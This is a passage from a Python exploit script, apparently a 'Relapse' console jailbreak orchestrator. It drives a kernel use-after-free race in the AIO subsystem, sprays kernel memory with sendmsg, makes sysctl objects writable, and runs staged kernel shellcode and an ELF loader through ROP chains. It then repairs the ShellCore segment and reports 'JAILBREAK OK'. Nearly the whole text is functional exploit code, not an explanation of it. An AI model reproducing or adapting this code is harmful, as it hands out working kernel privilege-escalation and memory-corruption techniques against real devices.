        args += struct.pack('<Q', self.LK + LK_OFFSETS['pipe2'])         # +0x10
        args += struct.pack('<Q', self.LK + LK_OFFSETS['aio_multi_cancel'])  # +0x18
        args += struct.pack('<Q', self.LK + LK_OFFSETS['close'])         # +0x20
        args += struct.pack('<Q', self.N + self.fw.sn['plt_memcpy'])     # +0x28
        args += struct.pack('<Q', self.LK + LK_OFFSETS['socket'])        # +0x30
        args += struct.pack('<Q', self.LK + LK_OFFSETS['setsockopt'])    # +0x38
        args += struct.pack('<Q', self.LK + LK_OFFSETS['jitshm_create']) # +0x40
        args += struct.pack('<Q', self.LK + LK_OFFSETS['mmap'])          # +0x48
        args += struct.pack('<Q', self.N + self.fw.sn['plt_pthread_create'])  # +0x50
        args += struct.pack('<Q', self.N + self.fw.sn['plt_pthread_join'])    # +0x58
        args += struct.pack('<Q', self.LK + LK_OFFSETS['kernel_dlsym'])  # +0x60
        args += struct.pack('<Q', kernel_data_base)                      # +0x68
        args += struct.pack('<iiii', master_rd, master_wr, victim_rd, victim_wr)  # +0x70
        args += struct.pack('<Q', fd_ptr)                                 # +0x80: fd_ptr (mega3 re-derives ofiles via pipe R/W)
        args += struct.pack('<Q', found_proc)                            # +0x88
        args += struct.pack('<II', ro['proc_aio_info'], ro['aio_group']['waiters'])  # +0x90
        args += struct.pack('<Q', elfldr_staging)                        # +0x98
        args += struct.pack('<I', len(elfldr_bin))                       # +0xA0
        args += struct.pack('<I', 0)                                     # +0xA4: pad
        args += struct.pack('<Q', self.N + self.fw.sn['plt_ioctl'])      # +0xA8: fn_ioctl
        args += struct.pack('<II', len(cleanup_ids), len(valid_aio_fds)) # +0xB0
        # +0xB8: cleanup_ids[], cleanup_fds[], output
        for cid in cleanup_ids:
            args += struct.pack('<I', cid)
        for fd in valid_aio_fds:
            args += struct.pack('<I', fd)
        args += b'\x00' * 0x28  # output struct

        chain = self.stage_recv_into(ARGS_ADDR, (len(args) + 0xF) & ~0xF)
        self._send_chain(chain)
        _recv_exact(conn, 4)
        conn.sendall(bytes(args).ljust((len(args) + 0xF) & ~0xF, b'\x00'))
        _recv_exact(conn, 4)

        SC_STACK = 0x10000
        chain = self.stage_mmap_fd(SC_STACK, 0xFFFFFFFF, prot=3, flags=0x1002)
        self._send_chain(chain)
        sc_stack_top = _u64(_recv_exact(conn, 8)) + SC_STACK

        result_abs_off = 0xB8 + len(cleanup_ids) * 4 + len(valid_aio_fds) * 4
        _phase('send_args')

        # ── Run mega3 ──
        print('[*] Running mega shellcode (pipe R/W)...')
        chain = self.stage_call_shellcode(
            sc_base + post_esc_entry_off, ARGS_ADDR,
            result_offset=result_abs_off, result_size=0x28,
            stack_top=sc_stack_top)
        self._send_chain(chain)
        result_data = _recv_exact(conn, 0x28, timeout=120)

        sc_zeroed = struct.unpack_from('<i', result_data, 0x00)[0]
        sc_aio_rv = struct.unpack_from('<i', result_data, 0x04)[0]
        sc_closed = struct.unpack_from('<i', result_data, 0x08)[0]
        sc_elfldr_rv = struct.unpack_from('<i', result_data, 0x0C)[0]
        sc_status = struct.unpack_from('<i', result_data, 0x10)[0]
        sc_rwpair0 = struct.unpack_from('<i', result_data, 0x18)[0]
        sc_rwpair1 = struct.unpack_from('<i', result_data, 0x1C)[0]
        sc_rwpipe0 = struct.unpack_from('<i', result_data, 0x20)[0]
        sc_rwpipe1 = struct.unpack_from('<i', result_data, 0x24)[0]

        print(f'  waiters zeroed: {sc_zeroed}/{len(cleanup_ids)}')
        print(f'  AIO cancel rv={sc_aio_rv}, fds closed={sc_closed}')
        print(f'  elfldr rv={sc_elfldr_rv}, status={sc_status}')
        print(f'  rwpair=[{sc_rwpair0},{sc_rwpair1}] rwpipe=[{sc_rwpipe0},{sc_rwpipe1}]')
        _phase('mega_shellcode')
        if sc_status != 0:
            return False, f'MEGA SHELLCODE FAIL status={sc_status}'

        # ── Restore ShellCore segment via crossed pipes ──
        repair_code_len = (len(repair_bin) + 0xF) & ~0xF
        chain = self.stage_recv_into(sc_base + POST_RETURN_REPAIR_OFFSET,
                                     repair_code_len)
        self._send_chain(chain)
        _recv_exact(conn, 4)
        conn.sendall(repair_bin.ljust(repair_code_len, b'\x00'))
        _recv_exact(conn, 4)

        repair_args = _pack_post_return_repair_args(
            self.LK + LK_OFFSETS['read'], self.LK + LK_OFFSETS['write'],
            (master_rd, master_wr, victim_rd, victim_wr),
            eboot_segs + dl['seg_addr'], orig_seg_addr,
            eboot_segs + dl['seg_size'], orig_seg_size)
        repair_args_len = (len(repair_args) + 0xF) & ~0xF
        chain = self.stage_recv_into(ARGS_ADDR, repair_args_len)
        self._send_chain(chain)
        _recv_exact(conn, 4)
        conn.sendall(repair_args.ljust(repair_args_len, b'\x00'))
        _recv_exact(conn, 4)

        print('[*] Restoring ShellCore segment via crossed pipes...')
        chain = self.stage_call_shellcode(
            sc_base + POST_RETURN_REPAIR_OFFSET, ARGS_ADDR,
            result_offset=0x40, result_size=0x18,
            stack_top=sc_stack_top)
        self._send_chain(chain)
        repair_result = _recv_exact(conn, 0x18, timeout=30)
        if len(repair_result) != 0x18:
            raise TimeoutError('post-return segment repair did not respond')
        repair_status, repair_step, after_addr, after_size = struct.unpack(
            '<iIQQ', repair_result)
        print(f'  repair status={repair_status} step={repair_step} '
              f'addr=0x{after_addr:x} size=0x{after_size:x}')
        if repair_status != 0 or after_addr != orig_seg_addr or \
                after_size != orig_seg_size:
            return False, 'SHELLCORE SEGMENT RESTORE FAILED'

        return True, f'JAILBREAK OK kbase=0x{self.kbase:x}'

    # ── Diagnostics ──

    def _run_diag(self):
        tests = ['ping', 'socketpair', 'aio_submit', 'aio_poll', 'setup_mini']
        for test in tests:
            chain = self.stage_diag(test)
            print(f'  {test}: ', end='', flush=True)
            self._send_chain(chain)
            data = _recv_exact(self.conn, 8, timeout=15)
            if len(data) < 8:
                print('FAIL')
                return False, f'DIAG FAIL: {test}'
            print(f'OK  0x{_u32(data,0):08x} 0x{_u32(data,4):08x}')
        return True, 'DIAG ALL OK'

    # ── UAF helpers ──

    def _claim_fresh_group(self, aio_fds=None):
        conn = self.conn
        waiter_count = self.tune['waiters']
        all_ids = []
        n_batches = (waiter_count + 3) // 4 + 1
        for bi in range(n_batches):
            chain = self.stage_setup_batch(bi + 100, n_per_batch=4)
            self._send_chain(chain)
            hdr = _recv_exact(conn, 4)
            n = _u32(hdr)
            ids_data = _recv_exact(conn, n * 4)
            _recv_exact(conn, n * 4)  # states
            pairs_data = _recv_exact(conn, n * 8)
            for j in range(n):
                all_ids.append(_u32(ids_data, j * 4))
                if aio_fds is not None:
                    aio_fds.extend([_u32(pairs_data, j * 8), _u32(pairs_data, j * 8 + 4)])
            if len(all_ids) >= waiter_count:
                break
        group_count = min(len(all_ids), waiter_count)
        return all_ids[:group_count], group_count

    def _steer_window(self, group_ids, group_count):
        conn = self.conn
        ro = self.ro

        chain = self.stage_race_load(group_ids, group_count,
                                      ro['oid_a']['arg1Byte1'],
                                      ro['oid_b']['visible'])
        self._send_chain(chain)
        _recv_exact(conn, 4)

        chain = self.stage_race_fire(group_count)
        self._send_chain(chain)
        rv_data = _recv_exact(conn, 8)
        wait_rv = struct.unpack_from('<i', rv_data, 0)[0]
        states = _recv_exact(conn, group_count * 4)
        print(f'  steer race: multi_wait rv={wait_rv}')

        first_pending = -1
        for i in range(group_count):
            if _u32(states, i * 4) & 0xFFFF == 1:
                first_pending = i
                break
        if first_pending < 0:
            return False

        chain = self.stage_cancel_read(group_ids, first_pending, 'kern.smp.cpus')
        self._send_chain(chain)
        data = _recv_exact(conn, 8)
        read_val = _u32(data, 4)
        expected = (self.kbase + self.ro['oid_b']['arg1Value']) & 0xFFFFFFFF
        print(f'  steer verify: rv={struct.unpack_from("<i", data, 0)[0]} val=0x{read_val:x} expected=0x{expected:x}')
        return read_val == expected

    def _arm_oid(self, tag, group_ids, group_count, target1_rva, target2_rva,
                 sysctl_name):
        TEST_VAL = 0x41414141
        required_decrements = (
            (self.ro['oid_original_kind'] >> 24) -
            (self.ro['oid_writable_kind'] >> 24)
        )
        if group_count - 2 < required_decrements:
            raise RuntimeError(
                f'{tag}: need {required_decrements} cancel heads, '
                f'have at most {group_count - 2} (increase waiters to {required_decrements + 2}+)'
            )

        use_sendmsg = (self.tune['spray_mode'] == 'sendmsg' and
                       self.spray_fd is not None)
        if use_sendmsg:
            print(f'  [{tag}] using sendmsg spray (fd={self.spray_fd})')

        max_attempts = 15 if required_decrements > 1 else 5
        for attempt in range(max_attempts):
            print(f'  [{tag}] attempt {attempt+1}/{max_attempts}')

            chain = self.stage_write_test(sysctl_name, TEST_VAL)
            self._send_chain(chain)
            data = _recv_exact(self.conn, 12)
            orig = _u32(data, 0)
            readback = _u32(data, 4)

            if readback == TEST_VAL:
                print('    Already writable!')
                chain = self.stage_write_test(sysctl_name, orig)
                self._send_chain(chain)
                _recv_exact(self.conn, 12)
                return True

            chain = self.stage_race_load(group_ids, group_count,
                                          target1_rva, target2_rva)
            self._send_chain(chain)
            _recv_exact(self.conn, 4)

            if use_sendmsg:
                mutex_kaddr = self.kbase + self.ro['node_mutex']
                target_kaddr = self.kbase + target2_rva
                num_reqs = self.tune['requests']
                heads = group_count - 1
                for ci in range(heads):
                    if ci == 0:
                        continue
                    chain = self.stage_race_fire_spray_and_test(
                        group_count, group_ids, ci, self.spray_fd,
                        target_kaddr, mutex_kaddr,
                        sysctl_name, num_reqs, TEST_VAL)
                    self._send_chain(chain)
                    data = _recv_exact(self.conn, 12)
                    orig = _u32(data, 0)
                    readback = _u32(data, 4)
                    print(f'    cancel #{ci}: orig=0x{orig:x} rb=0x{readback:x}', end='')

                    if readback == TEST_VAL:
                        print(' ← WRITABLE!')
                        chain = self.stage_write_test(sysctl_name, orig)
                        self._send_chain(chain)
                        _recv_exact(self.conn, 12)
                        return True
                    else:
                        print()
                continue

            chain = self.stage_race_fire(group_count)
            self._send_chain(chain)
            rv_data = _recv_exact(self.conn, 8)
            wait_rv = struct.unpack_from('<i', rv_data, 0)[0]
            states = _recv_exact(self.conn, group_count * 4)

            first_pending = -1
            state_summary = []
            for i in range(group_count):
                st = _u32(states, i * 4) & 0xFFFF
                state_summary.append(st)
                if first_pending < 0 and st in (1, 2):
                    first_pending = i
            n_pending = sum(1 for s in state_summary if s in (1, 2))
            n_done = sum(1 for s in state_summary if s not in (1, 2))
            print(f'    multi_wait rv={wait_rv}, first_pending={first_pending}, '
                  f'pending={n_pending}/{group_count} done={n_done}')
            print(f'    [diag] states: {" ".join(f"{s:x}" for s in state_summary)}')
            if n_done == 0:
                print('    [diag] all groups still pending — race window did not open')

            if first_pending < 0:
                continue

            mutex_kaddr = self.kbase + self.ro['node_mutex']
            num_reqs = self.tune['requests']
            heads = group_count - 1
            for ci in range(heads):
                if ci == first_pending:
                    continue
                chain = self.stage_cancel_and_test(
                    group_ids, ci, sysctl_name, TEST_VAL)
                self._send_chain(chain)
                data = _recv_exact(self.conn, 12)
                orig = _u32(data, 0)
                readback = _u32(data, 4)
                print(f'    cancel #{ci}: orig=0x{orig:x} rb=0x{readback:x}', end='')

                if readback == TEST_VAL:
                    print(' ← WRITABLE!')
                    chain = self.stage_write_test(sysctl_name, orig)
                    self._send_chain(chain)
                    _recv_exact(self.conn, 12)
                    return True
                else:
                    print()

        return False



def payload_setup(N, buf_off, fw, diag, **kw):
    """Relapse payload interface for exploit.py.
    Returns (build_cb, run_fn)."""
    CHAIN_B = N + buf_off + 0x41E90

    def build_cb(r):
        r.reload_loop(CHAIN_B, size=_RELOAD_SIZE, conn_fd_loc=r.conn_fd_loc)

    def run_fn(conn, N, LC, LK, kernel_base, fw, ko, **kw):
        orch = RelapseOrchestrator(conn, N, LC, LK, kernel_base, fw, ko, **kw)
        success, msg = orch.run(diag=diag)

        def send_done(done_msg):
            from exploit import _build_done_chain
            chain = _build_done_chain(orch, done_msg)
            orch._send_chain(chain)
            ack = _recv_exact(conn, 4, timeout=10)
            return ack == b'DONE'

        return success, msg, send_done

    return build_cb, run_fn
